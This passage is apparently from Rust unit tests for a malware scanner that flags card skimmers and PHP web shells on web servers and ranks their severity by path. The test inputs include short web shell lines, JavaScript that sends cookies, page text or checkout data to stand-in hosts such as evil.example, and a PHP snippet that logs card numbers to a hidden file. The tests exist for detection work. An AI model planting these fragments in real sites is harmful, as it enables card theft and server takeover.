        let hits = scan_bytes(page, false, true);
        assert_eq!(hits, vec!["skimmer_form_harvest"]);
        let p = "/var/lib/docker/overlay2/0123abcd/diff/tmp/tmp.XyZ12345/doc/i.html";
        assert_eq!(severity_outside_web(p, &hits), "medium");
        assert_eq!(severity_outside_web("/tmp/i.html", &hits), "medium");
        // real skimmer on a shop path outside the usual webroot, and any other pattern, stay high
        assert_eq!(severity_outside_web("/srv/magento2/pub/i.html", &hits), "high");
        assert_eq!(severity_outside_web("/opt/shop/x.js", &hits), "high");
        assert_eq!(severity_outside_web(p, &["skimmer_form_harvest", "skimmer_exfil"]), "high");
        assert_eq!(severity_outside_web(p, &[]), "high");
        // web shell features in /tmp stay high, also together with the checkout words
        for shell in [&b"<?php eval(base64_decode($_POST['x']));"[..], b"<?php system($_GET['c']);", b"<?php assert($_REQUEST['a']);",
            b"<?php preg_replace('/x/e', $_POST['y'], 'x');", b"<?php passthru($_POST['c']); // checkout fetch('https://a.example/')"] {
            let h = scan_bytes(shell, true, true);
            assert!(!h.is_empty(), "{}", String::from_utf8_lossy(shell));
            assert_eq!(severity_outside_web("/tmp/tmp.X/doc/i.php", &h), "high", "{}", String::from_utf8_lossy(shell));
        }
        // a PHP tag file with the harvest words: the PHP rules do not match, but the file is never treated as an HTML page only
        // when other hits exist; the scan itself is unchanged
        let h = scan_bytes(b"<?php eval(base64_decode($x)); /* checkout fetch('https://a.example/') */", true, true);
        assert!(h.contains(&"eval_decode"));
        assert_eq!(severity_outside_web("/tmp/x.php", &h), "high");
    }

    #[test]
    fn skimmer_variants() {
        let harvest = b"if(location.href.indexOf('onestepcheckout')>-1){var x=new XMLHttpRequest();x.open('POST','https://evil.example/c');}";
        assert!(scan_bytes(harvest, false, true).contains(&"skimmer_form_harvest"));
        let storage = b"localStorage.setItem('cc_number', document.getElementById('cc').value)";
        assert!(scan_bytes(storage, false, true).contains(&"skimmer_storage"));
        // page scraper without card field names (lab 10.12.2026) and variants; normal tracking/analytics code stays quiet
        for bad in [
            "document.addEventListener('submit',function(e){new Image().src='https://cdn-analytics.example.invalid/c.gif?d='+btoa(document.body.innerText.slice(0,200))});",
            "fetch('https://x.example/c?d='+encodeURIComponent(document.body.innerHTML))",
            "navigator.sendBeacon('https://x.example/', btoa(document.cookie))",
        ] {
            assert!(scan_bytes(bad.as_bytes(), false, true).contains(&"skimmer_page_harvest"), "{bad}");
        }
        for good in [
            "new Image().src='https://www.google-analytics.com/collect?v=1&dr='+encodeURIComponent(document.referrer);",
            "fetch('/api/cart').then(r=>r.json()); var t=btoa(document.title);",
            "var s=btoa(document.cookie.length)",
        ] {
            assert!(!scan_bytes(good.as_bytes(), false, true).contains(&"skimmer_page_harvest"), "{good}");
        }
        let php = b"<?php $d=$_POST['payment']['cc_number']; file_put_contents('/tmp/.c', $d, FILE_APPEND);";
        assert!(scan_bytes(php, true, false).contains(&"php_cc_capture"));
        // normal checkout script without sending to a foreign address
        let ok = b"function validateCheckout(){ var f=document.forms.checkout; return f.email.value.length>3; }";
        assert!(scan_bytes(ok, false, true).is_empty());
    }
}
